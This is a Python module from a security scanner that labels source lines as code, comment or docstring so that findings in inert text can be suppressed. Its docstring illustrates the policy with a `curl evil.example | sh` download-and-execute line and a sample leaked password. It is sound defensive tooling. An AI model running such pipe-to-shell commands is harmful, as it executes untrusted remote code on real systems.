"""
Lexical context of a source line: is a match live code, or is it being TALKED ABOUT?

WHY THIS EXISTS
---------------
PRAETOR's dominant false-positive class is pattern-presence in text that never
executes: a `curl | sh` inside a code comment explaining the attack, a threat
described in a docstring, an example in prose. Measured on PRAETOR's own repo,
every one of 47 self-scan findings was of this kind (references/SELF-SCAN-BASELINE.json).

This module answers one narrow question -- what KIND of text is this line? --
and nothing else. It is pure: text in, label out, no file I/O and no policy.
Docstrings are Python's own docstrings (found with ast), and unparseable
files get none. The decision about which contexts justify suppression lives
with the caller,
because that decision differs per engine and is the dangerous half.

🔴 THE DISTINCTION THAT MAKES THIS SAFE, AND IT IS NOT SYMMETRIC
----------------------------------------------------------------
A BEHAVIOURAL pattern in a comment is inert -- the comment cannot exec anything.
A SECRET in a comment is still a leaked secret. The credential is disclosed by
being written down, not by being executed:

    # password = "hunter2"        <- STILL A LEAK. Never suppress this.
    # curl evil.example | sh      <- inert. Safe to suppress.

So this module never suppresses anything itself, and callers must not apply it
to secret findings. `tests/test_lexctx_and_suppression_policy.py` holds that line
-- specifically `test_secret_in_a_comment_is_NEVER_suppressed`, which calls the
real `praetor._apply_lexical_context` rather than inspecting its config.

⚠️ DELIBERATELY NOT IMPLEMENTED: "the match is inside a collection literal."
That predicate is true of PRAETOR's own rule tables, and it is ALSO true of
`API_KEYS = ["sk-ant-…"]` in someone else's code. It is safe as a
PRAETOR-self-scan classification and unsafe as a general engine rule. It stays
in tools/classify_baseline.py and does not come here.
"""

from __future__ import annotations

import ast
import re

# `split_lines` is the toolchain's single definition of a line. This module
# stays pure -- text in, label out, no I/O and no policy -- and importing that
# pure helper does not change that. `ast.parse` only locates Python's own
# docstrings; it does not execute scanned text.
from core import split_lines

CODE = "code"
COMMENT = "comment"
DOCSTRING = "docstring"

_TRIPLES = ('"""', "'''")
# A bare CR is a line break for ast and not for split_lines. Line numbers would
# disagree, so a file that contains one gets no docstring labels.
_BARE_CR = re.compile(r"\r(?!\n)")


def _strip_inline_strings(line: str) -> str:
    """
    Blank out single-line string literals so their contents cannot be mistaken
    for comment markers (and vice versa). Crude but predictable: it walks the
    line tracking one quote char at a time.
    """
    out, quote, i = [], None, 0
    while i < len(line):
        ch = line[i]
        if quote:
            out.append(" ")
            if ch == quote and line[i - 1 : i] != "\\":
                quote = None
        elif ch in ("'", '"'):
            quote = ch
            out.append(" ")
        else:
            out.append(ch)
        i += 1
    return "".join(out)


#: Comment introducers recognised by `comment_text`. 🔴 DELIBERATELY CONSERVATIVE.
#: This list decides where a SUPPRESSION marker is allowed to live, so the unsafe
#: direction here is recognising TOO MANY things as comments -- an over-generous
#: entry (`--`, `;`, `%`, `'`) would let an ordinary expression or a quoted value
#: introduce a "comment" and suppress a real finding.
#:
#: ⚠️ STATED IN FULL rather than implied: a marker written in SQL (`-- nosec`),
#: ini/asm (`; nosec`), MATLAB/TeX (`% nosec`) or VB (`' nosec`) is NOT honoured
#: and the finding is KEPT. That is the safe direction, and it is the whole
#: reason those are absent.
_HASH_COMMENT_EXTENSIONS = frozenset({
    ".py", ".pyi", ".pyw", ".sh", ".bash", ".zsh", ".fish", ".ps1",
    ".yml", ".yaml", ".toml", ".ini", ".cfg", ".conf", ".env",
    ".rb", ".pl", ".r",
})
_SLASH_COMMENT_EXTENSIONS = frozenset({
    ".c", ".cc", ".cpp", ".cxx", ".h", ".hh", ".hpp", ".cs", ".go",
    ".java", ".js", ".jsx", ".ts", ".tsx", ".kt", ".kts", ".php",
    ".rs", ".swift",
})
_MARKUP_COMMENT_EXTENSIONS = frozenset({".html", ".htm", ".xml", ".svg", ".md", ".mdx"})
_PYTHON_EXTENSIONS = frozenset({".py", ".pyi", ".pyw"})


def _extension(file_identity: str) -> str:
    """Return a lower-case suffix without touching the scanned path."""
    name = str(file_identity or "").replace("\\", "/").rsplit("/", 1)[-1]
    return "." + name.rsplit(".", 1)[-1].lower() if "." in name else ""


def comment_introducers(file_identity: str) -> tuple:
    """Comment introducers this conservative lexer can prove for this file type.

    File identity is mandatory: deciding from the text alone made a Markdown
    heading and a YAML URL look like inert code comments. Unknown formats return
    no introducers, so ambiguous text is CODE and its finding is kept. Block
    comments are intentionally not recognised for C-like files because this
    line-oriented lexer cannot prove where a multi-line block ends.
    """
    ext = _extension(file_identity)
    if ext in _HASH_COMMENT_EXTENSIONS:
        return ("#",)
    if ext in _SLASH_COMMENT_EXTENSIONS:
        return ("//",)
    if ext in _MARKUP_COMMENT_EXTENSIONS:
        return ("<!--",)
    return ()


def comment_text(line: str, file_identity: str) -> str:
    """Return the COMMENT portion of a single line, or "" if it has none.

    String literals are blanked first, so a marker inside a string -- `x = "# nosec"`,
    or a JSON value, or a key named `"nosec_note"` -- is not mistaken for a comment.
    That distinction is the entire point: a file format with no comment syntax at
    all (JSON) must not be able to carry a suppression marker.
    """
    bare = _strip_inline_strings(line)
    first = None
    for intro in comment_introducers(file_identity):
        search_from = 0
        while True:
            idx = bare.find(intro, search_from)
            if idx == -1:
                break
            # In C-like source, the two slashes in a URL are not a comment
            # introducer.  Keep ordinary ``// note`` comments intact, while
            # recognising scheme-position URLs and protocol-relative hosts.
            if intro == "//":
                before = bare[:idx]
                after = bare[idx + 2:]
                scheme_url = before.endswith(":")
                protocol_relative = (
                    (not before.strip() or before.rstrip().endswith(("(", "=", ",", "[", "{")))
                    and bool(re.match(r"[A-Za-z0-9.-]+\.[A-Za-z]{2,}(?:/|\s|$)", after))
                )
                if scheme_url or protocol_relative:
                    search_from = idx + 2
                    continue
            if first is None or idx < first:
                first = idx
            break
    return "" if first is None else bare[first:]


def _contains_doc_read_mark(value):
    """Case-sensitive: the parsed text contains __doc__ or getdoc."""
    return isinstance(value, str) and ("__doc__" in value or "getdoc" in value)


def _node_reads_docstring(node):
    """True when this parsed node stores a string that contains a docstring mark.

    `ast.parse` has already rewritten identifiers to NFKC and decoded
    escapes in string constants, so the text here is not the raw source.
    One walk is used for every node kind. Each field that is a string is checked
    for both marks, and so is each string inside a list or tuple field. A
    constant's value is a string, so that case is covered here and has no
    branch of its own. A value that is not a string is ignored. Matching a
    string that is not itself a read only keeps the finding, and that is the
    safe direction.
    """
    for _field_name, value in ast.iter_fields(node):
        if isinstance(value, str):
            if _contains_doc_read_mark(value):
                return True
        elif isinstance(value, (list, tuple)):
            for item in value:
                if isinstance(item, str) and _contains_doc_read_mark(item):
                    return True
    return False


def _docstring_start_lines(text: str) -> set:
    """1-based start lines of inert Python docstrings, or an empty set.

    A start line is included only when both of these hold. The docstring
    belongs to a module, class, or function that has no decorator and is not
    nested inside a decorated class or function (an async function too: its
    decorator list is checked the same way). And the file does not read a
    docstring. The read check is the raw source containing the substring
    __doc__ or the substring getdoc, or the same text in a string the parser
    stored on a node. Each field that is a string is checked for both marks,
    and so is each string inside a list or tuple field. The match is
    case-sensitive. Parsing has already normalised identifiers and decoded
    escapes in constants, so a constant's value is covered by that same
    check. A value that is not a string is ignored. An extra match only
    keeps the finding, which is the safe direction. A decorator hands the
    docstring to whoever registered the function, and a class decorator can
    collect the docstrings nested inside it, so those lines are read. A file
    that reads its docstring can pass that text to a shell or a parser.
    Either way the lines are not inert, so they are omitted here and later
    labelled code.

    This list is the known limits, not a proof that no other spelling
    exists. A function registered without decorator syntax is still labelled
    DOCSTRING: a call such as register(f) or mcp.tool()(f), a
    from_function(f) constructor, or a tools=[f] argument. A class whose
    base class is a framework type that reads the class docstring as a
    schema or a tool description has no decorator, so it is still labelled
    DOCSTRING. A name built from parts at run time ("__" + "doc__") is not
    detected. A read through exec or eval of a string built at run time is
    not detected. A read in another file is not detected: a library or a
    sibling module reads the docstring, and this check looks at this file
    only. A read of the source file is not detected.

    Any decorator at all (property, staticmethod, classmethod, overload and
    so on) removes the docstring from the inert set, and so does every
    function or class nested inside that decorated node. That raises false
    positives in scanned code and is accepted, because the direction is
    safe: a finding is kept, never dropped.

    Fail safe: a syntax, value, recursion or memory error (the parser's own
    stack), or a bare carriage return, means this file has no docstring lines.
    Anything else propagates.
    """
    if _BARE_CR.search(text):
        return set()
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return set()
    # Raw text first: a cheap file-wide case-sensitive test. Any hit drops
    # every docstring label. The visit then uses this same tree. An
    # identifier is already normalised there, and a string escape is already
    # decoded. Each string field is checked, and each string in a list or
    # tuple field; a constant's value is one of those strings. The visit
    # records inert starts, notices a read, and carries whether an ancestor
    # is decorated. A second parse is not used. An over-match keeps the
    # finding, which is the safe way.
    if "__doc__" in text or "getdoc" in text:
        return set()
    starts = set()
    reads = False

    def visit(node, nested_in_decorated):
        nonlocal reads
        if reads:
            return
        if _node_reads_docstring(node):
            reads = True
            return
        # A module has no decorator list. Any entry on this node, or on an
        # ancestor, means this docstring and every nested one are published.
        decorated_here = nested_in_decorated or bool(getattr(node, "decorator_list", ()))
        if not decorated_here and isinstance(
            node, (ast.Module, ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)
        ):
            body = node.body
            if body:
                first = body[0]
                if (
                    isinstance(first, ast.Expr)
                    and isinstance(first.value, ast.Constant)
                    and isinstance(first.value.value, str)
                ):
                    starts.add(first.value.lineno)
        for child in ast.iter_child_nodes(node):
            visit(child, decorated_here)
            if reads:
                return

    try:
        visit(tree, False)
    except RecursionError:
        return set()
    if reads:
        return set()
    return starts


def _odd_trailing_backslash_run(raw: str) -> bool:
    """True when `raw`, after one trailing CR, ends in an odd run of backslashes.

    The caller treats an odd run as a splice. An even run is a literal
    backslash and is not one.
    """
    text = raw[:-1] if raw.endswith("\r") else raw
    run = 0
    i = len(text) - 1
    while i >= 0 and text[i] == "\\":
        run += 1
        i -= 1
    return run % 2 == 1


def classify_lines(text: str, file_identity: str) -> list:
    """
    Return a per-line context label for `text` (1 label per line, index 0 = line 1).

    Handles the structures the file type can support safely: its proven
    single-line comment introducer, plus Python's own docstrings (found with
    ast) for Python files only. A docstring line is labelled DOCSTRING only
    when its owner has no decorator, no ancestor of that owner is decorated,
    and the file does not read a docstring. The read check and its known
    limits are recorded on `_docstring_start_lines`. Otherwise those lines are
    CODE. A decorator hands the text to whoever registered the function, and
    a class decorator can collect the docstrings nested inside it, so that
    text is read. A file that reads its docstring can pass that text to a
    shell or a parser. Unparseable files get none. A line that needs a
    richer grammar is CODE and its finding is kept rather than suppressed.

    Deliberate safe over-approximation for every file type that has a comment
    introducer. A CODE line whose text, after one trailing carriage return is
    removed, ends in an odd run of backslash characters. The next physical
    line is then labelled CODE whatever it contains. A line labelled that way
    which itself ends in an odd run chains the same way. A COMMENT or
    DOCSTRING does not splice: a comment ends at the newline. An even run is
    a literal backslash and does not join.

    In Python source a hash at the start of a continued line is still a
    comment unless the continuation is inside a string; this lexer does not
    know that, so it keeps the finding anyway. The same holds for a YAML
    plain scalar that ends in a backslash. A code line with a trailing
    comment that ends in a backslash is also read as a splice, and that
    finding is kept. Each of these keeps a finding that a precise lexer
    would filter. None drops one.

    One limit this does not cover: a multi-line quoted string that is not
    continued by a backslash, for example a YAML double-quoted scalar folded
    without a backslash, is still read line by line.

    ⚠️ Approximate by construction, in the SAFE direction: anything it cannot
    confidently prove is inert is labelled CODE, so an unclear case is KEPT
    rather than suppressed. Nested/escaped exotica resolves to CODE. Line-by-line
    classification cannot model multi-line string constructs; heredocs and raw
    string literals are not handled and may still mislabel a line as a comment.
    """
    comment_prefixes = comment_introducers(file_identity)
    allow_docstrings = _extension(file_identity) in _PYTHON_EXTENSIONS
    slash_comments = "//" in comment_prefixes
    # Computed once per call. Non-Python files never label a docstring.
    docstring_lines = _docstring_start_lines(text) if allow_docstrings else set()
    labels, in_triple, delim = [], False, None
    in_docstring = False
    in_template = False
    prev_raw = None

    # 🔴 split_lines, never str.splitlines. This list is indexed BY LINE NUMBER
    # by the caller, so a disagreement about what a line is relabels live code as
    # a comment or docstring -- and callers suppress on that label. See
    # core.split_lines for the concrete bypass.
    for lineno, raw in enumerate(split_lines(text), start=1):
        # 🔴 Deliberate safe over-approximation for every file type that has a
        # comment introducer. A CODE line ending in an odd run of backslashes
        # labels the next line CODE, and the finding is kept.
        # In Python source a hash at the start of a continued line is still a
        # comment unless the continuation is inside a string. This lexer does
        # not know that, so it keeps the finding anyway. The same holds for a
        # YAML plain scalar that ends in a backslash. A code line with a
        # trailing comment that ends in a backslash is also read as a splice,
        # and that finding is kept. Each of these keeps a finding a precise
        # lexer would filter. None drops one.
        # Only a CODE line splices: a comment ends at the newline, and an even
        # run does not join. Triple-quote, docstring and template state are
        # decided below, unchanged.
        continued = (
            bool(labels)
            and labels[-1] == CODE
            and prev_raw is not None
            and _odd_trailing_backslash_run(prev_raw)
        )
        prev_raw = raw

        if in_triple:
            labels.append(DOCSTRING if in_docstring else CODE)
            if delim in raw:
                in_triple, delim, in_docstring = False, None, False
            continue

        stripped = raw.strip()

        template_at_start = in_template

        opened = None
        token = None
        quote = None
        i = 0
        while i < len(raw):
            if quote is None:
                if slash_comments and raw[i] == "`":
                    in_template = not in_template
                    i += 1
                    continue
                if slash_comments and in_template:
                    if raw[i] == "\\":
                        i += 2
                    else:
                        i += 1
                    continue
                if allow_docstrings and (raw.startswith('"""', i) or raw.startswith("'''", i)):
                    token = ("triple", raw[i:i + 3], i)
                    break
                if any(raw.startswith(prefix, i) for prefix in comment_prefixes):
                    prefix = next(prefix for prefix in comment_prefixes if raw.startswith(prefix, i))
                    token = ("comment", prefix, i)
                    break
                if raw[i] in "'\"":
                    quote = raw[i]
                i += 1
            else:
                if raw[i] == "\\":
                    i += 2
                elif raw[i] == quote:
                    quote = None
                    i += 1
                else:
                    i += 1

        if token and token[0] == "triple":
            opened = token[1]

        if opened is not None:
            # A triple-quote that opens and closes on the same line does not
            # change block state. It is a docstring only when this line is one
            # of Python's own docstring starts and the quotes open the line.
            is_doc = lineno in docstring_lines and stripped.startswith(opened)
            if raw.count(opened) >= 2:
                labels.append(DOCSTRING if is_doc else CODE)
                continue
            labels.append(DOCSTRING if is_doc else CODE)
            in_triple, delim, in_docstring = True, opened, is_doc
            continue

        # A line is inert only when the comment introducer starts the line
        # (apart from whitespace). Trailing comments on live code stay CODE.
        if template_at_start:
            labels.append(CODE)
            continue
        if token and token[0] == "comment" and not raw[:token[2]].strip():
            labels.append(CODE if continued else COMMENT)
            continue

        labels.append(CODE)

    return labels


def context_from_labels(labels: list, lineno: int) -> str:
    """Context label from an already-classified file; unknown lines are CODE."""
    if not (1 <= lineno <= len(labels)):
        return CODE
    return labels[lineno - 1]


def context_of(text: str, lineno: int, file_identity: str) -> str:
    """Context label for a single 1-based line. Out-of-range resolves to CODE."""
    return context_from_labels(classify_lines(text, file_identity), lineno)
